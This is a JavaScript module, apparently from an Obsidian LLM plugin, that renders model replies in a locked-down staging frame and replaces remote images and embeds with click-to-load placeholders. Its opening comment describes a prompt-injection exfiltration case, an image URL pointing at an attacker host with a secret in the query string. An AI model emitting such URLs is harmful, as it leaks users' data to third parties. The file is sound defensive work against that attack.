// Model replies can carry prompt-injected media such as ![](https://attacker/?d=<secret>). The browser fetches any
// media URL as soon as an element with that URL exists in a document without a blocking policy, so replies are
// rendered into a staging document whose Content-Security-Policy forbids remote loads, remote media is swapped for
// click-to-load placeholders, and only then is the result moved into the chat panel.

const { compiledRe2 } = require("../../shared/re2-cache");

// The pseudo-URL recorded for an iframe srcdoc, which has no address to review or strip.
const INLINE_DOCUMENT = "//srcdoc";
const LOCAL_PROTOCOLS = new Set(["app:", "data:", "blob:", "capacitor:"]);
const URL_ATTRIBUTES = ["src", "srcset", "poster", "data", "href", "xlink:href",
  "fill", "stroke", "filter", "clip-path", "mask", "cursor",
  "marker-start", "marker-mid", "marker-end"];
const CSS_URL_ATTRIBUTES = new Set(["fill", "stroke", "filter", "clip-path", "mask", "cursor",
  "marker-start", "marker-mid", "marker-end"]);
const MEDIA_SELECTOR = "img, picture, video, audio, source, track, iframe, frame, embed, object, input, image, use, link, feImage";
// Elements that can rebase URLs, navigate or run code once they are in the live document.
const ACTIVE_SELECTOR = "script, base, meta, form, animate, animateMotion, animateTransform, set";
const DANGEROUS_SCHEMES = new Set(["javascript:", "vbscript:"]);
const NODE_OBSERVERS = new WeakMap();
// Compiled through the shared RE2 cache on each use, because cached instances can be evicted and freed.
const CSS_URL = String.raw`(?i)url\(\s*(?:"(.*?)"|'(.*?)'|(.*?))\s*\)|@import\s+(?:"(.*?)"|'(.*?)')`;

// Mirrors the URL parser, which drops tabs and newlines anywhere and leading/trailing C0 controls and spaces.
function normalizeUrl(value) {
  let url = "";
  for (const char of value) {
    const code = char.charCodeAt(0);
    if (code !== 9 && code !== 10 && code !== 13) url += char;
  }
  let start = 0;
  let end = url.length;
  while (start < end && url.charCodeAt(start) <= 32) start++;
  while (end > start && url.charCodeAt(end - 1) <= 32) end--;
  return url.slice(start, end);
}

function isRemoteUrl(value) {
  if (typeof value !== "string") return false;
  const url = normalizeUrl(value);
  if (!url) return false;
  // Protocol-relative URLs inherit a scheme from the document and may reach the network.
  if (/^(?:[\\/]{2}|\/\\|\\\/)/.test(url)) return true;
  const scheme = /^([a-z][a-z0-9+.-]*):/i.exec(url);
  return scheme ? !LOCAL_PROTOCOLS.has(scheme[1].toLowerCase() + ":") : false;
}

// srcset is a comma-separated list of "url descriptor" candidates.
function srcsetUrls(value) {
  return typeof value === "string"
    ? value.split(",").map(candidate => candidate.trim().split(/\s+/)[0]).filter(Boolean)
    : [];
}

function cssUrls(text) {
  const urls = [];
  if (typeof text !== "string") return urls;
  const regex = compiledRe2(CSS_URL);
  regex.lastIndex = 0;
  // RE2 cannot represent unpaired surrogates; replacing them keeps the scan safe and only affects the captured text.
  const safeText = text.toWellFormed();
  for (let match; (match = regex.exec(safeText));) urls.push(match[1] ?? match[2] ?? match[3] ?? match[4] ?? match[5]);
  return urls;
}

function inlineDataDocument(node, name, value) {
  return (name === "src" || name === "data") &&
    ["iframe", "frame", "embed", "object"].includes(node.tagName.toLowerCase()) &&
    /^data:/i.test(normalizeUrl(value));
}

// Include node identity and the exact attribute values so approvals don't extend to changed or copied sources.
function mediaSources(element) {
  const urls = new Set();
  const sources = [];
  for (const node of [element, ...element.querySelectorAll("*")]) {
    for (const name of URL_ATTRIBUTES) {
      const value = node.getAttribute(name);
      if (value === null) continue;
      const candidates = name === "srcset" ? srcsetUrls(value)
        : CSS_URL_ATTRIBUTES.has(name) ? cssUrls(value) : [value];
      const remote = candidates.filter(isRemoteUrl);
      // Embedded data documents and srcdoc can load content of their own.
      if (inlineDataDocument(node, name, value)) {
        remote.push(INLINE_DOCUMENT);
      }
      if (!remote.length) continue;
      sources.push(node, name, value);
      for (const url of remote) urls.add(url);
    }
    if (node.hasAttribute("srcdoc")) {
      sources.push(node, "srcdoc", node.getAttribute("srcdoc"));
      urls.add(INLINE_DOCUMENT);
    }
  }
  return { urls: [...urls], sources };
}

function mediaKind(element) {
  const tag = element.tagName.toLowerCase();
  return tag === "img" || tag === "image" || tag === "picture" ? "image"
    : tag === "video" ? "video" : tag === "audio" ? "audio" : "embedded content";
}

function hostOf(url) {
  if (url === INLINE_DOCUMENT) return "";
  try { return new URL(url.startsWith("//") ? `https:${url}` : url).host; } catch { return ""; }
}

function placeholder(doc, element, urls, onActivate) {
  const kind = mediaKind(element);
  const hosts = [...new Set(urls.map(hostOf).filter(Boolean))];
  const host = hosts.length > 1 ? `${hosts[0]} and ${hosts.length - 1} more` : hosts[0] || "";
  const button = doc.createElement("button");
  button.className = "llms-remote-media";
  button.type = "button";
  button.textContent = `Load remote ${kind}${host ? ` from ${host}` : ""}`;
  button.title = `Blocked until you review it, because loading it contacts ${hosts.join(", ") || "a remote server"}.`;
  button.setAttribute("aria-label", button.textContent);
  button.addEventListener("click", event => {
    event.preventDefault();
    event.stopPropagation();
    onActivate(button, element, { kind, urls });
  });
  return button;
}

// Replaces remote media in `root` (which must belong to the staging document) with placeholders. All CSS is removed,
// because a reply's styles would otherwise apply to the whole app; only styles with remote URLs count as blocked.
//   allow(element, { kind, urls })  return true to keep an element as is (for example an allowlisted, low-risk host)
//   onActivate(button, element, { kind, urls })  runs when a placeholder is clicked
// Returns the number of blocked items.
function gateRemoteMedia(root, { allow = () => false, approved = new WeakMap(), stagedAllowed,
  onActivate = (button, element) => loadFull(button, element, approved) } = {}) {
  const doc = root.ownerDocument;
  const kept = new Set();
  let blocked = 0;
  for (const style of [...root.querySelectorAll("style")]) {
    if (cssUrls(style.textContent).some(isRemoteUrl)) blocked++;
    style.remove();
  }
  for (const element of [...root.querySelectorAll(ACTIVE_SELECTOR)]) element.remove();
  for (const element of [root, ...root.querySelectorAll("*")]) {
    if (element.nodeType !== 1) continue;
    for (const attribute of [...element.attributes]) {
      const name = attribute.name.toLowerCase();
      if (name.startsWith("on")) {
        element.removeAttribute(attribute.name);
        continue;
      }
      if (["href", "src", "action", "formaction", "poster", "data", "background"].includes(name)) {
        const scheme = /^([a-z][a-z0-9+.-]*):/i.exec(normalizeUrl(attribute.value));
        if (scheme && DANGEROUS_SCHEMES.has(scheme[1].toLowerCase() + ":")) {
          element.removeAttribute(attribute.name);
        }
      }
      if (CSS_URL_ATTRIBUTES.has(name) && cssUrls(attribute.value).some(isRemoteUrl)) {
        element.removeAttribute(attribute.name);
      }
    }
  }
  for (const element of [...root.querySelectorAll("[style]")]) {
    element.removeAttribute("style");
  }
  for (const element of [...root.querySelectorAll("[background]")]) {
    element.removeAttribute("background");
  }
  media: for (const element of root.querySelectorAll(MEDIA_SELECTOR)) {
    if (!root.contains(element)) continue;
    for (let parent = element.parentElement; parent !== root && parent; parent = parent.parentElement) {
      if (kept.has(parent)) continue media;
    }
    const tag = element.tagName.toLowerCase();
    if (tag === "input" && element.getAttribute("type")?.toLowerCase() !== "image") continue;
    // A <source> or <track> is handled together with its <picture>, <video> or <audio>.
    const parentMedia = tag === "source" || tag === "track" ? element.parentElement?.closest("picture, video, audio") : null;
    const target = parentMedia && root.contains(parentMedia) ? parentMedia : element;
    const { urls, sources } = mediaSources(target);
    const previous = approved.get(target);
    if (previous?.length === sources.length && sources.every((source, i) => source === previous[i])) {
      kept.add(target);
      continue;
    }
    approved.delete(target);
    if (!urls.length || !target.parentNode) continue;
    const details = { kind: mediaKind(target), urls };
    if (!urls.includes(INLINE_DOCUMENT) && allow(target, details)) {
      approved.set(target, sources);
      kept.add(target);
      stagedAllowed?.push(target);
      continue;
    }
    target.replaceWith(placeholder(doc, target, urls, onActivate));
    blocked++;
  }
  return blocked;
}

// Copies `element` into the placeholder's (live) document, which starts loading it.
function loadFull(button, element, approved) {
  if (!button.parentNode) return;
  const copy = button.ownerDocument.importNode(element, true);
  approved.set(copy, mediaSources(copy).sources);
  button.replaceWith(copy);
}

function strippedUrl(url) {
  try {
    const parsed = new URL(url.startsWith("//") ? `https:${url}` : url);
    return `${parsed.origin}${parsed.pathname}`;
  } catch {
    // An unparseable URL cannot be stripped safely, so it is emptied rather than kept with its query string.
    return "";
  }
}

// A copy of `element` whose remote URLs have no query string or fragment. Inline documents are dropped.
function withoutQueries(element) {
  const copy = element.cloneNode(true);
  for (const node of [copy, ...copy.querySelectorAll("*")]) {
    node.removeAttribute("srcdoc");
    for (const name of URL_ATTRIBUTES) {
      const value = node.getAttribute(name);
      if (value === null) continue;
      if (inlineDataDocument(node, name, value)) {
        node.removeAttribute(name);
        continue;
      }
      node.setAttribute(name, name === "srcset"
        ? value.split(",").map(candidate => {
          const [url, ...descriptor] = candidate.trim().split(/\s+/);
          return [isRemoteUrl(url) ? strippedUrl(url) : url, ...descriptor].join(" ");
        }).join(", ")
        : isRemoteUrl(value) ? strippedUrl(value) : value);
    }
  }
  return copy;
}

// Placeholder click handler that asks `review({ kind, urls })` how to proceed: "full" loads the element as written,
// "stripped" loads it without query strings and fragments, anything else leaves the placeholder.
function reviewedActivation(review, approved) {
  return async (button, element, details) => {
    if (button.disabled) return;
    button.disabled = true;
    try {
      const decision = await review(details);
      if (decision === "full") loadFull(button, element, approved);
      else if (decision === "stripped") loadFull(button, withoutQueries(element), approved);
    } catch (error) {
      console.error("[LLMs for Vaults] Remote media review failed:", error.message);
    } finally {
      button.disabled = false;
    }
  };
}

// Remote media in staging is blocked by this policy, so nothing is fetched before it is gated. Local app resources
// (vault images, embeds) still load.
const STAGING_POLICY = "default-src 'none'; img-src app: data: blob: capacitor:; media-src app: data: blob: capacitor:; " +
  "font-src app: data:; style-src 'unsafe-inline' app:";

const STAGING_TIMEOUT_MS = 5000;

// A hidden, same-origin iframe whose document carries STAGING_POLICY. Obsidian's renderer needs a document with a
// window (an inert `createHTMLDocument` never finishes rendering), so this is the staging area.
async function stagingFrame(doc) {
  const frame = doc.createElement("iframe");
  frame.setAttribute("aria-hidden", "true");
  frame.tabIndex = -1;
  frame.style.display = "none";
  frame.srcdoc = `<!doctype html><meta http-equiv="Content-Security-Policy" content="${STAGING_POLICY}"><body></body>`;
  let timer;
  const loaded = new Promise((resolve, reject) => {
    frame.addEventListener("load", resolve, { once: true });
    timer = setTimeout(() => reject(new Error("The staging frame did not load.")), STAGING_TIMEOUT_MS);
  });
  doc.body.appendChild(frame);
  try {
    await loaded;
  } catch (error) {
    frame.remove();
    throw error;
  } finally {
    clearTimeout(timer);
  }
  return frame;
}

function observeGatedNode(node, gateOptions, isCurrent) {
  const view = node.ownerDocument?.defaultView;
  if (!view?.MutationObserver) return;
  NODE_OBSERVERS.get(node)?.disconnect();
  let observer;
  const rerun = () => {
    if (!isCurrent()) return;
    observer.disconnect();
    gateRemoteMedia(node, gateOptions);
    observer.observe(node, { childList: true, subtree: true, attributes: true });
  };
  observer = new view.MutationObserver(rerun);
  observer.observe(node, { childList: true, subtree: true, attributes: true });
  NODE_OBSERVERS.set(node, observer);
}

// Renders Markdown with `render(markdown, container)` into a staging container that cannot load remote content,
// gates remote media, then moves the result into `node`. Returns the number of blocked items.
//   options.allow   see gateRemoteMedia
//   options.review  see reviewedActivation; without it a click loads the item as written
async function renderGatedMarkdown(node, markdown, render, { allow, review, isCurrent = () => true } = {}) {
  NODE_OBSERVERS.get(node)?.disconnect();
  const doc = node.ownerDocument;
  const frame = await stagingFrame(doc);
  try {
    if (!isCurrent()) return 0;
    const stagingDoc = frame.contentDocument;
    // Created by the panel's document so Obsidian's DOM helpers are present, then moved under the policy.
    const staging = stagingDoc.adoptNode(doc.createElement("div"));
    stagingDoc.body.appendChild(staging);
    await render(markdown, staging);
    if (!isCurrent()) return 0;
    const approved = new WeakMap();
    const gateOptions = { allow, approved, ...(review && { onActivate: reviewedActivation(review, approved) }) };
    const stagedAllowed = [];
    const blocked = gateRemoteMedia(staging, { ...gateOptions, stagedAllowed });
    node.replaceChildren(...[...staging.childNodes].map(child => doc.adoptNode(child)));
    // Allowed media was blocked by the staging policy; a fresh copy in the panel's document loads it.
    for (const allowed of stagedAllowed) {
      const copy = allowed.cloneNode(true);
      approved.set(copy, mediaSources(copy).sources);
      allowed.replaceWith(copy);
    }
    observeGatedNode(node, gateOptions, isCurrent);
    return blocked;
  } finally {
    frame.remove();
  }
}

module.exports = { INLINE_DOCUMENT, isRemoteUrl, srcsetUrls, cssUrls, strippedUrl, gateRemoteMedia, renderGatedMarkdown };
